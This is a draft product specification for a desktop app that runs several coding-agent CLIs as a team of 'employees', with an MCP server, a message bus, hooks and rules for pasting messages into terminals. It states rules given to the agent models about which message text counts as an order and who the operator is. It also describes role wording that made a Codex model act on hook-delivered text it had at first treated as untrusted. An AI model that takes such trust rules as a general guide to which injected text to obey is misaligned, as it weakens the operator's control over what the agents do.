# Agent Tower — product spec (draft 1)

Status: accepted. The V1 build starts (order of the operator, 2026-12-01; the plan is `docs/plan-v1.md`). Earlier: draft 3, after gate 1 and one check of the repairs (probes in `probes/`). Working name: "Agent Tower".
Date: 2026-11-19.

Labels in this document:
- **VERIFIED** = checked on this machine (flags: Claude Code 2.1.326, codex-cli 0.167.2).
- **PROBED** = a gate 1 probe ran it on this machine (Claude Code 2.1.329, codex-cli 0.170.0). Scripts and logs are in `probes/`.
- **NOT TRACED** = not checked. Do not build on it before milestone M0 proves it.

## 1. Purpose

One desktop app starts and manages many agent CLI sessions (Claude Code, Codex CLI, OpenCode).
It automates the relay work that the operator does by hand today:

- A specs agent writes a milestone.
- A milestone agent does the work and gives parts of it to helper agents.
- The operator copies prompts to the helpers and copies results back.
- The operator tells the specs agent that the milestone is done.

The app replaces the copy steps with a hierarchy of agents, a message bus and a task board.
The app also shows the work as a building with offices, because it must be fun to use.

Not a goal: to replace the agent CLIs. The app is a manager on top of them.

## 2. Decisions made by the operator

| # | Decision | Choice |
|---|---|---|
| D1 | App form | New standalone desktop app. Rust. |
| D2 | Session mode | The real CLI runs in a pseudo-terminal (PTY). The operator can type in it. |
| D3 | Autonomy | A permission policy for each role. Risky actions wait for the operator. |
| D4 | Work folders | One git worktree and one branch for each task. |
| D5 | Customisation (V1.0, 2026-11-23) | The panels are mods, except the agent CLI container. The layout and the style are customisable. A mod installs with one prompt to an agent. The design is section 11. Its decisions V1 to V19 (section 11.2) were accepted by the operator at gate 1 (2026-11-24, "accept all recommendations" of `.swarm/reports/T-24.md`). |
| D6 | Authority of a mod (V1.0) | A mod acts as the operator, limited to the capabilities that the operator approved. A mod is not an employee: the hierarchy rules of 4.4 do not apply to it. A mod never changes the permission policy (4.7), an employee file, the settings or the program paths, and never writes into a terminal (11.6). |

## 3. Terms

| Term | Meaning |
|---|---|
| Building | The full workspace of the operator. It holds the floors. It gives them nothing in common. |
| Floor | One project, shown as one company. A floor has a name, a working folder (CWD), a logo, an office image, its employees, its task board and its messages. |
| Employee | One agent on a floor. It has a name, a role, a manager, a CLI, a model, a reasoning effort and a permission policy. |
| Role | A set of goals and functions. Fixed roles: CEO, Project Manager. Other roles are free (Engineer, Reviewer, Specs Writer, ...). |
| Session | One running CLI process of one employee, in a PTY. An employee has zero or one live session. |
| Manager | The employee that another employee answers to. The CEO answers to the operator. |
| Task | One unit of work on the board of a floor. |
| Bus | The message system between employees. |

Out of scope as "employees": the internal subagents of a CLI (for example `.claude/agents/*`).
They stay internal to their CLI. The app does not show or manage them.

## 4. Behaviour

### 4.0 Floors

- The operator can create a floor at any time. The operator gives a working folder (CWD).
- All data of a floor is in `{CWD}/.swarm/` (layout in 4.9). One CWD has one floor.
- **If `{CWD}/.swarm/` exists:** the app imports its employees and settings. No setup step. If the
  `version` in `floor.toml` is newer than the app knows, the app refuses the import and says why.
- **If `{CWD}/.swarm/` does not exist:** the app starts the floor setup (4.0.1).
- The fixed roles (CEO, Project Manager) are always in a floor. The operator can add, change and remove the other employees at any time.
- All sessions of a floor start in the CWD of the floor by default. The one exception is a task worktree (4.8).
- If the CWD is not a git repository, the floor has no worktrees and no `task_merge`. All employees work in the CWD.
- **Isolation rule (hard):** each floor is a separate company. Floors do not share employees, tasks,
  messages, reports or sessions. No MCP tool can read or write the data of a different floor. The
  identity token of a session fixes its floor, and the server checks the floor on each call.
  Messages between floors are never possible, in this version and in later versions.

#### 4.0.1 Floor setup by a setup agent

A CLI agent does the setup, not a form. The operator selects Claude, Codex or OpenCode for it.

1. The app starts one session in the CWD: the **setup agent**. It is not an employee. It shows in a terminal tab.
2. The setup agent gets the **floor-init skill**: a text that the app owns. It says what to do, in which order, and which tools to use.
   The app gives it through the instructions mechanism of the CLI (4.6). A package as a native Claude skill is an option, NOT TRACED.
3. The setup agent reads `CLAUDE.md` and `AGENTS.md` in the CWD (and the README and the folder layout if they are not there) to understand the project.
4. It tells the operator what it understood. It suggests a floor name and a list of employees: role, name, manager, CLI, model, reasoning effort, permission policy, and a role text for each.
5. It asks the operator questions and changes the list until the operator agrees.
6. It writes the result with setup tools of the MCP server: `floor_configure(name, ...)`, `employee_define(...)`, `floor_setup_complete()`.
   The app validates each call and writes the files in `.swarm/`. The setup agent does not write in `.swarm/` directly.
7. On `floor_setup_complete()`, the app makes the images (logo, office, icons), stops the setup session and opens the floor with the CEO.

The setup tools exist only for the setup session. Employee sessions do not get them.
The operator can cancel the setup. Then the app writes no `.swarm/` folder.

### 4.1 Hierarchy and flow

1. The operator talks to the CEO of a floor by default. The operator can also open any session tab and type in it.
2. The CEO sends each request to the correct employee. For a feature request, that is the Project Manager.
3. The Project Manager creates tasks, assigns them, and follows them to completion.
4. An assigned employee does the task and reports the result to its manager through the bus and the task status.
5. The manager reports up. The CEO tells the operator.

Scope of the CEO: one CEO for each floor in version 1. A building-level CEO is a later option.

### 4.2 Session lifecycle

An employee exists in the database when it has no session. A session is started on demand.

| Action | Who can do it | Result |
|---|---|---|
| Start | The manager of the employee (through an MCP tool), or the operator | A new CLI process starts in a PTY with the role instructions and the MCP configuration. |
| Continue | The same | The message goes to the live session. If the session stopped and had one turn or more, the app resumes it by its CLI session ID. A session with no turn cannot be resumed (the CLI has no conversation); the app starts a fresh one (`claude --resume <id>` VERIFIED flag; `codex resume <id>` VERIFIED subcommand). "Had a turn" means a `working` status event, that is the first `UserPromptSubmit`. PROBED on 2026-11-21 with Claude `haiku`: a session that was stopped 0.8 s after that event and a session that was stopped at once after it (the first prompt sent, no answer) both had the prompt in the transcript file, so `claude --resume` kept the CLI session ID and showed the first prompt in its history. Evidence: `/tmp/agent-tower-review/gaps/claude-resume/`. |
| Stop | The manager, or the operator | The process stops. The transcript stays. |
| Fresh start | The manager, or the operator | Stop, then start with a new CLI session and an empty context. |

Rule: only the direct manager chain and the operator can start or stop an employee.

Start rules (from the gate 1 probes; the parts that are not probed are marked):
- **Clean environment.** The app builds the environment of each CLI process. A session gets the environment of the login
  shell of the operator, so that `cargo`, `pnpm`, `NVM_DIR`, `JAVA_HOME` and a proxy work as in a terminal. The operator asked for this
  rule on 2026-11-20. The app runs `$SHELL -lic` one time when it starts (15 s limit), lays the result over its own environment
  (a name from the shell wins), and copies all variables to the session. If the capture fails, the session gets the environment of the app.
  These names stay out: `CLAUDECODE` and `CLAUDE_CODE_*`; `PWD`, `OLDPWD`, `SHLVL`, `_`; `TOWER_*`, `BASH_FUNC_*` and `TAURI_*`;
  and `ANTHROPIC_API_KEY`, `ANTHROPIC_AUTH_TOKEN`, `ANTHROPIC_BASE_URL`, `OPENAI_API_KEY`, `OPENAI_BASE_URL` (a key in the environment changes
  how the CLI logs in and who pays). `PATH` is built: the folders of the programs that the app found, then the `PATH` of the parent, then `/usr/bin`
  and `/bin`. `TERM` is `xterm-256color` when the parent has none. An inherited `CLAUDE_CODE_CHILD_SESSION` turns transcript saving off, and then resume has nothing to resume.
- **Working folder and programs.** The app always sets the working folder of the process (the PTY library starts in `$HOME` by default, PROBED at gate 2).
  The app starts `claude`, `codex`, `opencode`, `node` and its hook program by absolute path, because a desktop PATH does not contain them (PROBED at gate 2).
- **Session ID.** Claude: the app makes a UUID and gives it with `--session-id`. Codex: no flag sets the ID. The app reads it
  from the `SessionStart` hook, which fires only at the first prompt. A Codex session with no prompt cannot be resumed; the app starts it fresh.
  The app stores the ID when it gets it, not at the end of the turn.
  OpenCode: no flag sets the ID. OpenCode makes it at the first prompt, and it comes in the `session_id` field of the hook payloads, as for Codex. Resume: `opencode --session <id>`.
- **Explicit permission mode.** The app always gives the permission mode. With no flag, Claude takes the mode from the user settings of the operator.
- **First message.** Each session start has a first message. The app gives it as the `[PROMPT]` argument of the CLI, not by typing
  (PROBED at step 0 for both CLIs: the prompt runs after the operator answers a startup dialog). If the operator starts a session with no text, the app uses a short default message of the role.
  OpenCode: the first message is `--prompt=<text>` (one argument, so a text that starts with `-` stays a message). OpenCode ignores `--prompt` when `--session` is set (PROBED),
  so on a resume the adapter sets `TOWER_RESUME_SESSION=<id>` (always) and `TOWER_RESUME_PROMPT=<text>` (when there is a first message). The plugin of the app sends that text as a prompt to the session. A start sets neither variable.
- **Startup dialogs.** A dialog at start (folder trust, Codex "Hooks need review", Codex "Update available") blocks the session, and no hook fires before it.
  Claude shows no trust dialog in a git worktree of a trusted repository. Codex gets `-c 'projects={"<path>"={trust_level="trusted"}}'`
  (PROBED) and `-c check_for_update_on_startup=false` (PROBED at step 0: with the flag, no update dialog shows). The app never types into a session that is in `starting`.
  A session that stays in `starting` for more than 20 s gets the status `question`, so the operator looks at its tab.
- **Codex daemon.** The app starts Codex with `--no-daemon` (PROBED: it works). A shared daemon of a different version (0.171.0) runs on this machine. If the TUI uses it without the flag, and if `-c` settings apply there, is NOT TRACED.
- **Codex hook trust.** Codex asks the operator to trust each hook command one time. The trust is lost if the command text changes.
  Thus the hook commands are the same text for all sessions, and the identity of the employee goes in the environment only.
  The command text holds the path of `tower-hook`. Seen on 2026-11-21: an app that ran from another build folder showed "Hooks need review: 8 hooks are new or changed" and the session waited in `question`; the app never answers that dialog (the choices write the trust into `~/.codex`). The operator trusts the hooks once for each build path.
- **Codex resume.** `codex resume <id>` sends no hook event until its first prompt (found live on 2026-11-21: a resumed session with no prompt stayed in `starting`, and after 20 s the status showed a false `question`). So a Codex resume with no text from the operator gets a short default first message: "The operator resumed your session, <Name>. Say that you are ready in one short sentence." A Claude resume sends `SessionStart` by itself and gets no message. Evidence: `/tmp/agent-tower-review/gaps/codex/`.
- **OpenCode (PROBED with OpenCode 1.19.6 on 2026-11-24; the source of truth is the module comment of `crates/core/src/adapter/opencode.rs`).** The adapter gives the config of the session in the variable `OPENCODE_CONFIG_CONTENT` (JSON text).
  OpenCode merges it with the config files of the operator, so the app changes no file of OpenCode. OpenCode has no command hooks. It loads a plugin, a JavaScript file that the app writes next to the hook socket (`opencode-tower-plugin.js`), and the config names it as `file://<folder of the socket>/opencode-tower-plugin.js`.
  The plugin turns the events of OpenCode into the hook payloads of 4.3 and runs the hook program (`TOWER_HOOK`) for each one. The config also has `autoupdate: false` and `share: "disabled"`.
  OpenCode has no effort flag, so the effort of the employee is not used. The model goes in `--model <provider/model>`, for example `zai-coding-plan/glm-5.4`. The operator logs in one time with `opencode auth login`. The program `opencode` is optional: only an OpenCode employee needs it.
- **App crash.** When the app stops, the PTYs close and all CLI processes stop. After a restart, the sessions show as `stopped` and can be resumed.
- **Start for open work (T-34, T-74; DECISION (operator, 2026-11-25)).** In each pass of the floor watcher (every 3 s, `FLOOR_WATCH_PAUSE`, `crates/core/src/app/mod.rs:127`), the app starts each employee that has open work and no live session. Open work is a ready message, or a task in `todo` or `in_progress` assigned to it (`start_open_work`, `crates/core/src/app/bus.rs:2083`). A task with an open sub-task is not open work; the app stops after 2 starts in a row that fail or end before a turn; `/exit`, Ctrl+D or two Ctrl+C typed by the operator count as a stop by hand (the full rule is in 4.9). It does not start an employee whose session the operator stopped by hand. Each start takes a `START_LIMIT` slot. The floor setting `auto_start = false` at the top of `.swarm/floor.toml` turns these starts off (default on; `FloorStore::auto_start`, `crates/core/src/store.rs:1457`).
- **The online tools of the account (V1, DECISION (operator, 2026-11-25), G13).** An employee gets no ChatGPT plugin or app and no claude.ai connector, unless the field `account_tools = true` of its employee file turns them on. The start flags are in `docs/spec-projects-delivery.md` C.6.

### 4.3 Status

Each session has one status. The office view and the tabs show it.

| Status | Meaning |
|---|---|
| `starting` | Process started, CLI not ready |
| `working` | A turn is in progress |
| `idle` | Turn ended, nothing waits |
| `question` | The agent waits for a person: a permission prompt, a startup dialog, or the loop limit |
| `done` | The agent set its task to `review` or `done`, and its turn ended |
| `stopped` | No live process |

The source is the hooks of the CLI (PROBED for both CLIs). Claude gets them with `--settings <json>`.
Codex gets them with `-c 'hooks.<Event>=[...]'`. OpenCode gets them from the plugin of the app (4.2). Each hook sends its JSON payload to the app on a local socket.

One state machine for each session. The last event wins. "Last event" means the last event that the table below maps; ignored events do not count. The app does not count submits against stops
(Codex steering gives 2 submits and 1 stop; a Claude queued message starts a turn with no new submit).

| Event | Claude | Codex | OpenCode (the plugin sends it) | New status |
|---|---|---|---|---|
| `SessionStart` | fires when the CLI is ready | fires only at the first prompt | 2.5 s after the plugin loads, when no turn started before (the prompt takes input only then; a paste before that time is lost) | Claude and OpenCode: `idle`. Codex: stays `starting` until this first hook event, then `working` |
| `UserPromptSubmit`, `PreToolUse`, `PostToolUse` | yes | yes | `UserPromptSubmit` on `session.status` `busy` after an idle time; `PostToolUse` on `permission.replied`, `question.replied` and `question.rejected`; no `PreToolUse` | `working` |
| `PermissionRequest` | yes, 40 ms after `PreToolUse` | yes | on `permission.asked` and `question.asked` (the question tool) | `question` |
| `Stop` | yes | yes | on `session.idle` | `idle` (or `done`) |
| `Interrupt` | does not exist | yes, on Esc | only when the plugin cannot start the turn for a message that the app gave at a blocked `Stop` | `idle` |
| `SessionEnd` or process exit | yes | yes (PROBED at step 0) | process exit | `stopped` |

Special cases:
- **Codex start.** A Codex session leaves `starting` only on its first hook event. Screen output is not a signal, because a startup dialog
  also draws output and then waits. A paste into such a dialog selects its default option (for example "Update now"). So a Codex session
  with no prompt yet never gets a paste; its first message is the `[PROMPT]` argument.
- **OpenCode start.** An OpenCode session goes to `idle` at `SessionStart`, so a paste is allowed with no prompt before it (unlike Codex). Only the first session of the process counts. A session that has a parent is a subagent: the plugin ignores its events, but its permission question is a question for the operator.
  When the hook program answers a `Stop` with `{"decision":"block","reason":...}` (a message waits, 4.5), the plugin sends the reason as a prompt to the session (`client.session.promptAsync`), and the turn continues.
- **Claude interrupt.** Esc fires no hook (PROBED). The app sees the keys of the operator. Rule (PROBED at step 0): Esc or Ctrl-C in a `working` or `question` session, then no hook event and 2 s with no PTY output, gives `idle`. The output stopped 0.03 to 0.14 s after the key in each probe; a second Ctrl-C adds one redraw at 0.8 s. Two Ctrl-C at the idle prompt in 0.8 s end the process, and `SessionEnd` gives `stopped`.
- **Claude queued turn (PROBED).** A message that is submitted during a turn starts a second turn after the `Stop`, with no event at its start.
  Claude adapter rule: a `UserPromptSubmit` that comes while the status is `working` sets a "queued turn" mark. The next `Stop` keeps `working` and clears the mark. The `Stop` after it gives `idle`.
  Claude can also put such a prompt into the turn that runs (the report of a subagent, the notification of a background task). Then it sends the same `UserPromptSubmit`, but no queued turn follows and no second `Stop` comes. So the `Stop` that clears the mark starts a quiet watch: if the output stays quiet for 2000 ms, the status is `idle`. A turn that runs writes output all the time, so it keeps `working`.
  That `idle` (or `done`) does not permit a paste (T-76): a real queued turn can be quiet for 2 s before its first hook event, and a paste with Enter just after a `PreToolUse` approves the tool (probe P8, T-60). A waiting message goes out at the next `Stop` through the Stop hook, as in `working`, or by paste after the next mapped hook event (a `Stop`, a `SessionStart`, or a turn that the Esc/Ctrl-C rule ends), or by paste after 10 s with no PTY output and no hook event (`QUIET_HOLD_MS`: then no queued turn runs). Output and each hook event start the 10 s again. The status shown stays `idle` or `done`.
- **`Notification` (Claude).** Used only when `notification_type` is `permission_prompt`, as a backup for `PermissionRequest` (it comes 6 s later, PROBED),
  and only if `PreToolUse` is still the last event of the session. Thus a late notification cannot set `question` again after the operator answered. The type `idle_prompt` is ignored.
- **`SubagentStop` (Claude)** is ignored. It fires for internal agents on most turns.
- **Permission denied (PROBED at step 0).**
    - Codex: a deny (the "No" option or Esc) fires `Interrupt` in less than 0.1 s. `Interrupt` gives `idle`. No other rule is necessary.
    - Claude: a deny fires no hook. No `Stop` comes, and the late `Notification` is cancelled. The turn ends and the CLI waits for the operator.
      Rule: in `question`, an operator key starts a watch. If a hook event comes (`PostToolUse` or `PreToolUse` after an approval), that event sets the status.
      If no hook event comes and the PTY has no output for 2 s, the status becomes `idle`.
      If no hook event comes and the PTY output continues 2 s after an Enter or a digit key, the status becomes `working`: the operator approved, and the tool runs
      (PROBED: an approved long command fires no hook until it ends). A wrong `working` is safe, because the app pastes only in `idle` and `done`, and in `working` only for Codex behind the prompt gate (4.5).
      This works because the permission prompt draws output each 0.6 s, a working turn each 0.1 s, and the idle prompt draws nothing.
- **Startup dialogs have unsafe defaults (PROBED at step 0).** Enter on the Claude trust dialog selects "No, exit". Enter on the Codex update dialog selects "Update now".
  This is one more reason for the rule that the app never types into `starting`.
- **Stop that the app blocked (M2).** When the Stop hook of the app returns `block` to deliver messages (4.5), the turn continues with no new event. That `Stop` keeps `working`. The next `Stop` gives `idle`. Built on 2026-11-21 (Claude and Codex): the app tells the machine `StopBlockedByApp` after it wrote the answer and before the machine gets that `Stop`.
- The facts about `SubagentStop`, `Notification` timing and the Codex `Interrupt` event are PROBED.

Fallback for a CLI with no hooks: PTY output activity gives `working` or `idle` only. Codex can also give
turn end with `notify` and approval prompts with OSC 9 escape codes, with no hook trust (PROBED).

### 4.4 The MCP server of the app

The app is the MCP server. Each session gets the server in its start configuration
(Claude: `--mcp-config` with the URL and a `headers` entry; Codex: `-c mcp_servers.tower.url=...`, `bearer_token_env_var` and `default_tools_approval_mode="approve"`; OpenCode: the entry `mcp.tower` of the config, type `remote`, with the `url` and the header `Authorization: Bearer {env:TOWER_MCP_TOKEN}`; all PROBED). Without the `approve` setting, Codex asks the operator before each tool call of the app..

Identity: the app puts a token for the employee in the server URL or environment at start.
An agent cannot act as another employee.

Transport: one local HTTP MCP endpoint in the app, with a bearer token for each session (PROBED for both CLIs with a test server).
The Rust crate for it is NOT TRACED (item N8). Plan B is a hand-written HTTP endpoint with JSON responses, which the test server proves is sufficient.

Tool group "tasks" (a light Jira):

| Tool | Purpose |
|---|---|
| `task_create(title, description, parent?)` | Create a task on the floor board |
| `task_assign(task, employee)` | Assign. Only to employees below the caller in the hierarchy |
| `task_update(task, status, note?, report?)` | Status: `todo`, `in_progress`, `blocked`, `review`, `done`. `report` is the path of the report file (see 4.10) |
| `task_merge(task)` | `pm`, `ceo` (and the operator in the UI). The app merges the task branch into the main branch (see 4.8). Changed in M3 (2026-11-21): the `ceo` may merge too |
| `task_diff(task)` | Any employee of the floor. The diffstat and the patch of the task branch, cut at 60000 bytes (added in M3, 2026-11-21) |
| `task_get(task)` / `task_list(filter)` | Read the board |
| `task_comment(task, text)` | Add a note or a result summary |

Tool group "people":

| Tool | Purpose |
|---|---|
| `org_chart()` | The employees of the floor, with role, manager and status |
| `employee_start(employee, message)` | Start or continue a session of a direct report, with a first message |
| `employee_stop(employee, fresh?)` | Stop, or stop and prepare a fresh start |

Tool group "look" (added 2026-11-22, any employee of the floor; rules in `docs/ipc-final.md`):

| Tool | Purpose |
|---|---|
| `floor_look()` | The name, the description and the logo state of the floor |
| `floor_logo_set(file)` | Make the logo from a picture file of the project (PNG, JPEG, WebP). No image API |
| `floor_look_set(name?, description?)` | Change the name and the description of the floor |

Tool group "floor" (added 2026-12-02, W1.13; only the token of the Floor Manager, which has the scope "floor"; W spec C.2, `docs/ipc-w1.md` section 5). That token can call only these six tools and the three look tools; an employee token cannot call these six:

| Tool | Purpose |
|---|---|
| `floor_get()` | The name, the description, the defaults, the projects and the number of employees |
| `floor_configure(cli?, model?, effort?)` | Change the defaults of the floor for new employees. Not the default policy |
| `project_list()` | The projects of the floor. Before Part B, one project: `main` |
| `employee_list(project?)` | The employees of a project, with the policy, `account_tools`, the live state, a waiting proposal and the role text |
| `employee_define(project?, slug, ...)` | Add or change an employee. A policy with fewer prompts and `account_tools = true` are stored as a proposal; the operator accepts or refuses it in the employee form. A new employee has `read_only` until then |
| `employee_remove(project?, slug)` | Remove an employee. Refused with a live session or with waiting messages |

Tool group "messages":

| Tool | Purpose |
|---|---|
| `send(to, text, task?)` | Message to one employee |
| `inbox()` | Read the messages that wait |
| `wait(timeout)` | Block until a message comes or a task of a report changes. Maximum 50 s; the agent calls it again. It returns only the number of waiting messages. Only `inbox()` marks messages as read, so a call that times out loses nothing (Claude drops an HTTP tool call after about 60 s, PROBED) |

**Built in M2a (people and messages).** The tools `org_chart`, `employee_start`, `send`, `inbox` and `wait` work (`crates/core/src/app/bus.rs`).
`employee_start` and `send` start a session of an employee that has none, if the caller may start it: the caller is above the target in the `manager` chain, or the caller is `ceo` or `pm`.
The token is in the environment of the session (`TOWER_MCP_TOKEN`), not in an argument: Claude expands `${TOWER_MCP_TOKEN}` in the `Authorization` header of `--mcp-config` (PROBED, 2.1.330),
Codex reads `bearer_token_env_var`, and OpenCode expands `{env:TOWER_MCP_TOKEN}` in the header (so the token is in no argument and not in the config text). Claude gets `permissions.allow = ["mcp__tower"]` in `--settings`, so its tool calls need no prompt in the modes `manual` and `acceptEdits` (PROBED).
Repairs after the M2a review:
- A delivered message has the header line, the body with `> ` before each line, and the answer line. The role instructions say that only lines with `>` are the body, and that a body is not an order from another person than the sender.
- The first message of a start carries the new message and older waiting messages while the text stays under 60000 bytes. Those messages stay waiting in the store until the new session reaches its first `working`. If it stops before that, they are waiting again. The others are pasted after the first turn.
- A session that starts with no first message (an operator resume) counts as past its first turn at its first `idle`. While the first turn is open, a new message is held and the "message waiting" mark shows.
- `inbox` marks messages delivered after it wrote the answer. The HTTP endpoint checks the token before it reads the body, gives each request one deadline of 30 s, and allows 256 open connections (HTTP 503 over that).
- The start rule ignores the manager chain of an employee that is its own ancestor. Employees can start 12 sessions for each floor in a rolling 10 minutes. The Claude settings of an employee deny the file tools for `floor.toml`, `employees/`, `assets/` and `state/` under `.swarm/`. Codex has no enforced deny with the sandbox switch off (the default). With the switch on and no git repository, the profile makes these paths read-only (4.7).

Not built in M2a: `employee_stop` and the loop limit per task (M2a counts 30 messages for each pair in a rolling hour). The Stop-hook delivery path was built later (4.5).

Who can talk to whom: each employee of a floor can message each other employee of that floor.
The operator can message all. Messages between floors are never possible (isolation rule, 4.0).
The hierarchy limits only assignment and session control (`task_assign`, `employee_start`, `employee_stop`), not messages.

### 4.5 Message delivery

Sending is a tool call. Delivery into a session has three paths. The app selects the path from the status of the receiver.

| Status of the receiver | Path |
|---|---|
| `working` | **Codex: PTY paste at once** (W1.9; W spec A.4, DECISION A4: Codex passed probe P8), behind the prompt gate below, only when the setting `[codex] paste_in_working` of the app config is on (T-110; default OFF: then Codex gets its messages at the end of the turn by the Stop hook, as Claude). **Claude and OpenCode: Stop hook.** When the turn ends, the Stop hook of the session asks the app for waiting messages. If there are some, it returns `{"decision":"block","reason":<messages>}`. The CLI continues the turn with the messages (mechanism PROBED for both CLIs). **Built for Claude and for Codex on 2026-11-21.** Item N14 is closed: Codex acts on the text (PROBED, 3 of 3). |
| `idle`, `done` | **PTY paste.** The app writes `ESC[200~` + text + `ESC[201~`, then `\r` alone (bracketed paste; PROBED for both CLIs, also with multi-line text). The bytes go in parts of at most 4 KB (W1.9, below). |
| `question`, `starting` | **No delivery.** The messages stay in the queue. |
| `stopped` | The messages stay in the queue. `employee_start` from a manager resumes the session with them. |

**The paste in `working` and the prompt gate (W1.9, W spec A.4 and A.5).**
- A paste goes out in `idle` and `done` (the rules below), and in `working` only for a CLI that passed probe P8 (Codex), after the first `UserPromptSubmit` of the session. Never in `question`, `starting` or `stopped`, never with a draft, never while the gate mark is set, and never while a dialog of the CLI can be open (T-110: from a gate event until the `PostToolUse` with its `tool_use_id`, or, for a `PermissionRequest`, which has no `tool_use_id`, until the turn ends; a `PostToolUse` of a parallel tool call does not open the paste). The `\r` goes only when the PTY takes it at once (`poll`). Claude in `working` gets no paste: each waiting message goes into the turn at its next `PostToolUse` (the hook path, W1.11, below), with a draft or not, or at the end of a turn with no tool call by the Stop hook. The `idle` of a Claude queued-mark quiet watch permits no paste (T-76, G-9).
- `tower-hook` asks for an answer on `PermissionRequest` and on `PreToolUse` of a question tool (`AskUserQuestion`, `ExitPlanMode`). It waits while the connection lives, 20 s at the most, and never prints a decision. The command text of the hook does not change.
- The router of the hook events sets the gate mark of the session at once, outside the session mutex. The paste writes in parts of at most 4 KB and reads the mark before each part and while a part waits. When the mark is set, or a part is not written in 2 s, the paste closes the bracketed paste if needed, writes no `\r`, sets the draft flag, and stops. The message is not delivered. The tab shows "A message is in the input box; it was not sent."
- Then the gate event takes the session mutex, sets `question`, and clears the mark. The app closes the connection of the hook (no decision) when `SETTLE` (128 ms, probe P8 step 3) passed since the last write of a paste. The `PreToolUse` of a question tool also gives `question`.
- A part that was in the writer when the paste stopped is written when the CLI reads again. It has no `\r`: the `\r` is always a part of its own, the last one.

**The hook path of a working Claude (W1.11, W spec A.4).** The Claude adapter sets `TOWER_POST_TOOL_REPLY=1`, so `tower-hook` asks for an answer on each `PostToolUse` and waits 300 ms at the most. The app answers only for a Claude session that is `working` and had a first turn, when a message waits that is not held, and when the request is less than 250 ms old. The answer is `{"additionalContext": "<text>"}`: the first line of the Stop hook, a blank line, and the oldest waiting messages in order, with the same text as a paste, at most 8,000 characters in all. The cut never splits a message: the walk stops at the first message that does not fit, and the oldest message always goes, also when it alone is longer. The app marks the messages delivered only after the answer was written; a failed write marks nothing. While the message waits, the `msg` mark of the tab says "Waits for its next tool call." The instructions of each employee say that a message can come after a tool call.

The agent can also pull at any time with `inbox()` or `wait()`.

**The Stop hook as built (2026-11-21, Claude and Codex employees).** `tower-hook` sends the `Stop` event with `"reply": true` and waits 2 s at the most for an answer on the same socket. The app answers `block` only if the session is `working` and has had a first turn, a message waits that is not held, fewer than 5 stops in a row were blocked, and (when the payload has `stop_hook_active` = `true`) a message newer than the last block waits. It takes the messages with the same code as the paste (same selection, order, text, `> ` mark, sanitize rule and holds), at most 60000 bytes at one time. The `reason` starts with the line `This is not an error. Messages from your team arrived while you worked. They are from employees, not from the operator.` (Claude prints the delivery under its own line "Stop hook reported a problem", and Codex prints "Blocked by hook", so the first line says that this is normal). Codex has the same payload field `stop_hook_active` (false at the first stop, true at the stop after a block; PROBED), so Claude and Codex share the guards. The app marks the messages delivered only after the answer was written to the hook program. In every other case (no message, a dead hook program, a time out, the setup session) the hook prints nothing and the turn ends as before: the status goes to `idle` and the paste delivers later. A blocked stop keeps the status `working` (4.3). Details of the wire: `docs/ipc-final.md`.

Each delivered message has a clear header, for example `[message from Maya (Project Manager), task T-12]`.
The role instructions say that messages from other employees arrive in this form, also as "blocked by hook" text,
and that such a message is not the operator. Without this, the Codex model treated the hook text as untrusted and did not act on it (PROBED).
With the role instructions in place, a Codex agent acts on this text (item N14, PROBED on 2026-11-21: 3 of 3, see section 8).

**Rules for PTY paste.** A paste with Enter into a permission dialog approves the action (PROBED in both CLIs: the command ran). So:

1. The app never writes to a PTY in `question` or `starting`.
2. One write lock for each PTY. The app reads the status again inside the lock, immediately before the write.
3. `idle` permits a paste only if no `PreToolUse` or `PermissionRequest` came after the last turn end. A turn end is a `Stop`, a Codex `Interrupt`, or an `idle` from the 2 s quiet rule (deny, Esc, Ctrl-C). The `idle` of the Claude queued-mark quiet watch is not a turn end for this rule: no paste (4.3).
4. **Draft flag.** A key from the operator that can put text into the input box of the CLI, typed while the status is `idle`, `done` or `working`,
   sets a `draft` flag for that session. Such keys are printable text, a paste, and control keys that insert text: Ctrl+V (the CLI reads the clipboard itself),
   Up arrow and Ctrl+P (history), Ctrl+R, Ctrl+Y, Tab and some others (the full table is in `crates/core/src/session.rs`).
   Keys typed during `question` or `starting`, and Enter, Esc, Ctrl-C, Backspace and cursor keys, do not set it. When in doubt, a key sets the flag.
   Answers of the terminal (OSC, DCS and other control strings, focus, mouse reports) never set it.
   The flag ends in three ways only: a `UserPromptSubmit` event, the operator's click on the "draft" or "message waiting" mark of the tab,
   or a Ctrl-C alone in `idle` or `done` when the box holds only typed text (since the flag went on: only text, a paste, edit keys and
   terminal answers; no Enter, Esc, Tab, history key, click, and no key in `question` or `starting`). Ctrl-C empties the box of the three CLIs;
   Esc does not; Ctrl-C does not close the Claude `/help` dialog, and in `working` it keeps the text (PROBED, `probes/logs/t38-draft-keys.md`).
   There is no automatic clear. Reason (PROBED in the M1 review): a slash command such as `/help` fires no hook and leaves a dialog open;
   a paste into that dialog loses the message and can select an option.
   The app does not paste while the flag is set, because the draft and the message become one prompt (PROBED).
5. The operator can type in a tab at any time. Operator input always has priority.

The Claude queued-turn rule of 4.3 is a part of this protection. Without it, the probe showed `idle` for 1.3 s while a queued turn ran.

Other safety rules:
- A message can never answer a permission prompt. Only the operator answers prompts, in the terminal tab.
- Loop limit: no limit holds or refuses a message (T-28, W spec A.8). A pair over a limit gives the operator one notice and one check task (see "Answers and exchanges" below).

**Answers and exchanges (2026-11-21).** Reason: in a live run with two Codex employees, each one sent "QUINCE DONE" to the other, 24 times in all, until the models stopped by themselves (evidence: `/tmp/agent-tower-review/sandbox2/live/`, the file `db.json`, the rows 2 to 24 of `messages`, and the terminal logs). In an earlier run two agents sent "noted", "confirmed" and "no further action" four times after a task was done. Each such message costs a model turn of the operator's limits. There were two causes. Each delivered message ended with the line `Answer with the tool send(to="<slug>", ...).`, which tells the receiver to answer every message. And the app had no limit on a chain: only 30 messages from one employee to one other in a rolling hour (`LOOP_LIMIT`), and 60 task messages. The rules (all in `crates/core/src/app/bus.rs`):
1. *The text.* Each delivered plain message ends with this line (the same for a paste, the Stop hook, `inbox` and the first message of a start): `To answer, use the tool send(to="<slug>", ...). Answer only if this message gives you work or asks a question. Do not answer a message that only confirms, reports "done" or says thanks: end your turn.` The instructions of each employee have the same rule, and: "When you get the result that you asked for, do not confirm it to the sender. Tell the operator or your manager only if they wait for it." A task status message and a merge or discard message of the app do not ask for an answer: they end with `Do not send a message back for this status message.` A task assignment keeps its orders, with the order to tell the assigner about the report.
